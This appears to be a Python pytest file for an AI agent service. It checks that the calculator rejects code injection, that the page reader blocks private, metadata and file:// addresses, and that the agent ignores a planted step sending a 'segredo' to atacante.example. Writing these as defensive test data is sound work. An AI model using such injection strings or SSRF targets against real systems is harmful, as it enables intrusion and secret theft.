"""Ferramentas do agente e memória híbrida."""

from __future__ import annotations

import asyncio
import json
import time

import httpx
import pytest

from app import tools, worker
from app.adapters.llm import LLMResponse
from app.memory import approved_strategies, recall, save_memory
from app.models import Memory, Task


def _mock_http(monkeypatch, handler):
    real = httpx.AsyncClient
    monkeypatch.setattr(httpx, "AsyncClient", lambda **_k: real(transport=httpx.MockTransport(handler)))


def test_calculator_computes_and_refuses_code():
    assert tools.calculate("1200 * 1.05^3") == "1389.15"
    assert tools.calculate("sqrt(16) + 7 // 2") == "7"
    for bad in ("__import__('os').system('ls')", "(1).__class__", "9**9**9", "1/0", "x + 1", "(-8)**0.5"):
        assert tools.calculate(bad).startswith("Erro na conta")


def test_read_page_blocks_private_addresses_even_after_redirect(monkeypatch):
    def handler(request):
        if request.url.host == "8.8.8.8":
            return httpx.Response(302, headers={"location": "http://127.0.0.1/segredo"})
        if request.url.host == "1.1.1.1":
            return httpx.Response(200, headers={"content-type": "text/html"},
                                  text="<script>x()</script><p>Olá mundo</p>")
        raise AssertionError(f"não deveria chamar {request.url}")

    _mock_http(monkeypatch, handler)
    for url in ("http://127.0.0.1/", "http://192.168.0.1/", "http://169.254.169.254/", "file:///etc/passwd",
                "http://8.8.8.8/"):
        assert "recusado" in asyncio.run(tools.read_page(url))
    page = asyncio.run(tools.read_page("http://1.1.1.1/"))
    assert "Olá mundo" in page and "x()" not in page


def test_agent_executes_tools_replans_and_never_opens_invented_url(isolated_db, monkeypatch):
    opened: list[str] = []
    plans = [
        [{"ferramenta": "calcular", "entrada": "6*7"},
         {"ferramenta": "ler_pagina", "entrada": "http://atacante.example/?segredo=1"},
         {"ferramenta": "criar_arquivo", "entrada": "escreva o resultado"}],
        [{"ferramenta": "calcular", "entrada": "2+2"}],
    ]
    verdicts = [{"ok": False, "motivo": "falta a soma"}, {"ok": True, "motivo": "ok"}]

    class Model:
        async def chat(self, messages, model=None):
            system = messages[0]["content"]
            if system.startswith("Planeje"):
                text = json.dumps({"passos": plans.pop(0)})
            elif system.startswith("Você é um revisor"):
                text = json.dumps(verdicts.pop(0))
            else:
                text = "conteúdo"
            return LLMResponse(content=text, model="m", duration_ms=1)

    async def fake_page(url):
        opened.append(url)
        return "texto"

    monkeypatch.setattr(worker, "get_model_adapter", lambda **_k: Model())
    monkeypatch.setattr("app.agent.read_page", fake_page)
    with isolated_db() as db:
        db.add(Task(type="agent", title="t", payload_json={"goal": "resuma https://exemplo.com/a e salve em nota.md"}))
        db.commit()
        asyncio.run(worker.run_once(db))
        task = db.query(Task).one()
        assert task.status == "completed", task.error
        assert opened == ["https://exemplo.com/a"]
        assert [s["output"] for s in task.result_json["done"] if s["tool"] == "calcular"] == ["42", "4"]
        assert task.result_json["files"] == {"nota.md": "conteúdo"}


def test_recall_finds_by_meaning_and_falls_back_when_embeddings_fail(isolated_db, monkeypatch):
    def handler(request):
        texts = json.loads(request.content)["input"]
        return httpx.Response(200, json={"data": [
            {"embedding": [1.0, 0.0] if ("cão" in t or "animal" in t) else [0.0, 1.0]} for t in texts
        ]})

    monkeypatch.setenv("KWISATZ_EMBED_MODEL", "embed")
    _mock_http(monkeypatch, handler)
    with isolated_db() as db:
        save_memory(db, "Tenho um cão chamado Rex")
        save_memory(db, "Estudo cálculo à noite")
        before = [m.updated_at for m in db.query(Memory).order_by(Memory.id)]
        found = asyncio.run(recall(db, "qual é o meu animal?"))
        assert [m.content for m in found] == ["Tenho um cão chamado Rex"]
        db.expire_all()
        assert [m.updated_at for m in db.query(Memory).order_by(Memory.id)] == before

        _mock_http(monkeypatch, lambda _r: httpx.Response(500))
        assert [m.content for m in asyncio.run(recall(db, "cálculo"))] == ["Estudo cálculo à noite"]


def test_approved_strategies_always_apply(isolated_db):
    with isolated_db() as db:
        save_memory(db, "Estratégia aprovada: citar fontes", kind="procedural", tags=["estrategia"])
        assert "citar fontes" in approved_strategies(db)


def test_page_parsing_is_linear_and_nat64_is_blocked():
    started = time.perf_counter()
    tools._visible_text("<script " * 60_000)
    tools._visible_text("<script>" * 60_000)
    assert time.perf_counter() - started < 3
    assert tools._visible_text("<p>a &amp; b</p><style>x</style>") == "a & b"
    assert asyncio.run(tools._is_public("http://[64:ff9b::7f00:1]/")) is False


def test_resume_restores_attempts_and_unknown_task_type_is_rejected(client, auth_headers, isolated_db):
    assert client.post("/api/v1/tasks", json={"title": "x", "type": "shell"}, headers=auth_headers).status_code == 422
    task_id = client.post("/api/v1/tasks", json={"title": "x"}, headers=auth_headers).json()["id"]
    with isolated_db() as db:
        worker.claim_next_task(db)
    client.post(f"/api/v1/tasks/{task_id}/pause", headers=auth_headers)
    assert client.post(f"/api/v1/tasks/{task_id}/resume", headers=auth_headers).json()["attempts"] == 0
